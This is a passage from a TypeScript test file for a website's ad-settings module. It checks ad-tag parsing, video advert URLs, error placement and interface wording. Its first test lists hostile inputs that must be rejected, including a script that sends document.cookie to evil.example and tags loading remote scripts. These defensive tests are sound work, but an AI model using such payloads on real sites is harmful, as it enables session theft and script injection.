      '<img src=x onerror="alert(1)">', '<script>fetch("https://evil.example/"+document.cookie)</script>', '<script src="http://evil.example/a.js"></script>',
      `${REAL.banner}<script>alert(1)</script>`, REAL.native.replace('async', 'async onload="alert(1)"'), '<iframe srcdoc="<b>x</b>"></iframe>', '<a href="https://evil.example">x</a>',
      '<ins class="adsbygoogle" data-ad-client="ca-pub-1"></ins><script>(adsbygoogle = window.adsbygoogle || []).push({});</script>', 'x'.repeat(2001), '', '<script src="https://1.2.3.4/x.js"></script>',
    ];
    for (const text of hostile) for (const p of ['adsterra', 'adcash', 'other'] as const) {
      const r = readAd(text, p);
      expect(r.ok, `${p}: ${text.slice(0, 60)}`).toBe(false);
      expect(!r.ok && r.reason, text.slice(0, 60)).toMatch(/^[A-Z].*\.$/);
      expect(!r.ok && r.reason).not.toMatch(NO_WORDS);
      expect(!r.ok && r.reason).not.toMatch(/evil|alert|<script|cookie/);
    }
  });
  it('the formats that appear by themselves take their own tags only', () => {
    expect(readAuto(REAL.socialBar, 'socialBar')).toMatchObject({ ok: true, tag: { format: 'socialbar' } });
    expect(readAuto(REAL.popunder, 'popunder')).toMatchObject({ ok: true, tag: { format: 'popunder' } });
    expect(readAuto(`${REAL.adcashLib}${REAL.adcashAutoTag}`, 'autotag')).toMatchObject({ ok: true, tag: { zone: 'a0wqptuneg' } });
    expect(readAuto('aclib.runInPagePush({ zoneId: \'1234567\', maxAds: 2 })', 'socialBar')).toMatchObject({ ok: true, tag: { format: 'inpagepush', maxAds: 2 } });
    expect(readAuto(REAL.banner, 'popunder')).toEqual({ ok: false, reason: 'This is a banner. It belongs under “Your ads”.' });
    expect(readAuto(REAL.adcashAutoTag, 'popunder')).toEqual({ ok: false, reason: 'This place takes an Adsterra Popunder tag or an Adcash Pop-Under tag.' });
    expect(readAuto(REAL.popunder, 'autotag')).toMatchObject({ ok: false, reason: 'This is a Popunder or Social Bar tag. This place takes an Adcash AutoTag tag.' });
    const wide = readAuto('<script src="https://b.example.net/tag.min.js" data-zone="9999999"></script>', 'other');
    expect(wide.ok && 'parts' in wide && makePageTag('Monetag', wide.parts)).toEqual({ ok: true, tag: OTHER_PAGE });
    expect(makePageTag('', [])).toMatchObject({ ok: false });
  });
  it('a video advert takes Adcash\'s address only', () => {
    expect(readVideo('https://youradexchange.com/video/select.php?r=12594734')).toEqual({ ok: true, tag: VAST });
    for (const bad of [REAL.banner, REAL.popunder, 'https://evil.example/vast.xml', 'http://youradexchange.com/video/select.php?r=12594734', 'hello']) {
      const r = readVideo(bad);
      expect(r.ok, bad).toBe(false);
      expect(!r.ok && r.reason).not.toMatch(NO_WORDS);
    }
  });
  it('taking a tag away switches its format off', () => {
    const a = setAuto({ ...emptyAds(), auto: { ...emptyAds().auto, popunder: { on: true, tag: POP } } }, 'popunder', null);
    expect(a.auto.popunder).toEqual({ on: false, tag: null });
    expect(setAuto(emptyAds(), 'popunder', POP).auto.popunder).toEqual({ on: false, tag: POP }); // a tag alone switches nothing on
    expect(setVideo({ ...emptyAds(), video: { ...emptyAds().video, on: true, tag: VAST } }, null).video.on).toBe(false);
  });
  it('says how many places an ad fits before it is added', () => {
    expect(fitsLine(withAds([], ['post']), AB(728, 90))).toBe('It fits 2 places.');
    expect(fitsLine(withAds([], ['page']), AB(160, 600))).toBe('No page with ads has a place this size.');
  });
});

describe('what is wrong, and where it is shown', () => {
  it('the server\'s reasons land in their part, each with what it is about', () => {
    const ads = withAds(FIVE);
    const e = fieldErrors({ 'ads.pool.1': 'the host must be text', 'ads.units.postTop.phone': '728x90 does not fit here; use 320x50', 'ads.side.desktop': 'must be a list of spots', 'ads.pages.papers': 'this website has no such pages', 'ads.auto.popunder.tag': 'it is switched on but has no tag', 'ads.video.perVisit': 'must be a whole number from 1 to 20', 'ads.on': 'must be true or false', ads: 'unknown field "x"' });
    expect(errorsByPart(e, ads)).toEqual({
      pool: ['Adsterra 728x90: The host must be text.'],
      where: ['Posts, strip above the text, phones: 728x90 does not fit here; use 320x50.'],
      side: ['Large displays: Must be a list of spots.'],
      pages: ['Past papers: This website has no such pages.'],
      auto: ['Popunder: It is switched on but has no tag.'],
      video: ['Most in one visit: Must be a whole number from 1 to 20.'],
      master: ['Must be true or false.'],
      save: ['Unknown field "x".'],
    });
  });
  it('every reason the module can give has a part; one for a field this version does not know stands beside Save', () => {
    const broken = fullSetting() as unknown as Record<string, unknown>;
    const { errors } = checkAds({ ...broken, on: 1, layout: 'x', amount: 'x', pool: [1], units: { x: 1 }, side: 1, auto: {}, video: {}, verify: [1], pages: {}, later: 1 }) as { errors: Record<string, string> };
    const parts = new Set(Object.keys(errors).map(partOf));
    expect(parts).toEqual(new Set(['master', 'where', 'pool', 'side', 'auto', 'video', 'pages', 'save']));
  });
  it('the same checks run here before anything is sent, also the ones of this website', () => {
    expect(localErrors(fullSetting(), 'mayobe')).toEqual({});
    expect(localErrors({ ...fullSetting() }, 'wildlife')).toHaveProperty('pages.papers');
    expect(localErrors({ ...emptyAds(), auto: { ...emptyAds().auto, autotag: { on: true, tag: null } } })).toEqual({ 'auto.autotag.tag': 'It is switched on but has no tag.' });
    // longer than one field may be: said here, in words, not sent and refused without a reason
    const wide = OTHER(300, 250) as Extract<Unit, { network: 'other' }>;
    wide.parts = [{ el: 'script', src: `https://a.example.net/${'a'.repeat(290)}`, attrs: Object.fromEntries(Array.from({ length: 10 }, (_, i) => [`data-x${i}`, 'b'.repeat(80)])) }];
    expect(localErrors(startManual(withAds([wide], ['post']))).ads).toBe(ADS_TEXT.tooLong);
  });
  it('numbers of the video adverts', () => {
    expect(videoNumber('skipAfter', '15')).toBe(15);
    expect(videoNumber('skipAfter', '16')).toBeNull();
    for (const bad of ['', '-1', '1.5', '1e2', 'five', null]) expect(videoNumber('minSeconds', bad), String(bad)).toBeNull();
    expect(rangeText('everyMinutes')).toBe('A whole number from 0 to 1,440.');
    for (const k of VIDEO_NUMBERS) expect(videoNumber(k, (VIDEO_LIMITS as Record<string, { first: number }>)[k].first)).not.toBeNull();
  });
});

describe('reading the stored value and the server\'s answers', () => {
  it('a value is taken only when it is exactly what the websites accept, and as a copy', () => {
    const d = adsDefaults();
    const a = asAds(d)!;
    expect(a).toEqual(d);
    a.pages.post = true;
    expect((d as unknown as Ads).pages.post).toBe(false);
    for (const bad of [null, 'x', [], {}, { ...adsDefaults(), extra: 1 }, { ...adsDefaults(), on: 'yes' }]) expect(asAds(bad)).toBeNull();
  });
  it('sameAds does not mind the order of keys, and tells a list from an object', () => {
    const a = fullSetting();
    const b = JSON.parse(JSON.stringify(a)) as Ads;
    b.video = Object.fromEntries(Object.entries(b.video).reverse()) as Ads['video'];
    expect(sameAds(a, b)).toBe(true);
    b.video.perVisit += 1;
    expect(sameAds(a, b)).toBe(false);
    expect(sameAds([], {})).toBe(false);
  });
  it('the group of GET site/settings', () => {
    const rev = 'a'.repeat(32);
    expect(asAdsGroup({ groups: { ads: { label: 'Advertisements', values: { ads: adsDefaults() }, rev, stepUp: true } }, options: {} })).toEqual({ state: 'ok', ads: adsDefaults(), rev });
    expect(asAdsGroup({ groups: { details: {} } })).toEqual({ state: 'none' }); // an admin: the server shows no such group
    expect(asAdsGroup({ groups: { ads: { values: { ads: null }, rev } } })).toEqual({ state: 'missing' });
    expect(asAdsGroup({ groups: { ads: { values: { ads: { on: true } }, rev } } })).toEqual({ state: 'unknown' });
    for (const bad of [null, {}, { groups: [] }, { groups: { ads: { values: { ads: adsDefaults() }, rev: 'nope' } } }, { groups: { ads: 'x' } }]) expect(asAdsGroup(bad)).toBeNull();
  });
  it('the answer of a save', () => {
    expect(asAdsSaved({ state: 'unchanged', group: 'ads' })).toEqual({ state: 'unchanged' });
    expect(asAdsSaved({ state: 'published', commit: 'a'.repeat(40), group: 'ads' })).toEqual({ state: 'published', commit: 'a'.repeat(40) });
    for (const bad of [null, { state: 'published', group: 'ads' }, { state: 'published', commit: 'zz', group: 'ads' }, { state: 'unchanged', group: 'details' }, { state: 'done', group: 'ads' }]) expect(asAdsSaved(bad)).toBeNull();
  });
});

describe('the words of the screen', () => {
  const strings = (v: unknown): string[] => (typeof v === 'string' ? [v] : v && typeof v === 'object' ? Object.values(v).flatMap(strings) : []);
  it('no "code", no apology, no plea, no exclamation mark, and no promise of money', () => {
    const all = [ADS_TEXT, PAGE_INFO, PLACEMENT_INFO, DEVICE_INFO, SPOT_INFO, SIDE_INFO, AUTO_INFO, VIDEO_INFO].flatMap(strings);
    expect(all.length).toBeGreaterThan(120);
    for (const s of all) {
      expect(s, s).not.toMatch(NO_WORDS);
      expect(s, s).not.toMatch(/\bearn|\bincome|\brevenue|\bprofit|\bCEO\b/i);
    }
    expect(ADS_TEXT.otp).toContain('authenticator one-time password (OTP)');
  });
  it('the honest notes are there', () => {
    expect(AUTO_INFO.popunder.warn).toMatch(/dislike.*AdSense refuses/);
    expect(ADS_TEXT.pupils).toContain('block adult and betting ads');
    expect(ADS_TEXT.pagesNever).toMatch(/exam results pages, search, contact and the newsletter page/);
    expect(SIDE_INFO.desktop.rule).toMatch(/stays in view while the reader scrolls/);
    expect(SIDE_INFO.phone.rule).toMatch(/half a screen/);
    expect(ADS_TEXT.consent).toMatch(/only after a reader accepts the cookie notice/);
  });
  it('lists read like a sentence', () => {
    expect([listed([]), listed(['a']), listed(['a', 'b']), listed(['a', 'b', 'c'], 'or')]).toEqual(['', 'a', 'a and b', 'a, b or c']);
  });
});

describe('ads and pages are ready, but the main switch is off', () => {
  const ready = { ...withAds([AB()], ['post']), on: false };
  it('says so only then', () => {
    expect(stillOff(ready, 'mayobe')).toBe(true);
    expect(stillOff({ ...ready, on: true }, 'mayobe')).toBe(false);
    expect(stillOff({ ...ready, pool: [] }, 'mayobe')).toBe(false); // the steps at the top already say what is missing
    expect(stillOff({ ...withAds([AB()], []), on: false }, 'mayobe')).toBe(false);
    expect(stillOff({ ...withAds([AB()], ['papers']), on: false }, 'wildlife')).toBe(false); // a page kind that website does not have
  });
  it('turning on from there leaves the chosen pages as they are', () => {
    const next = turnOn(ready, true, 'mayobe');
    expect(next.on).toBe(true);
    expect(next.pages).toEqual(ready.pages);
  });
});
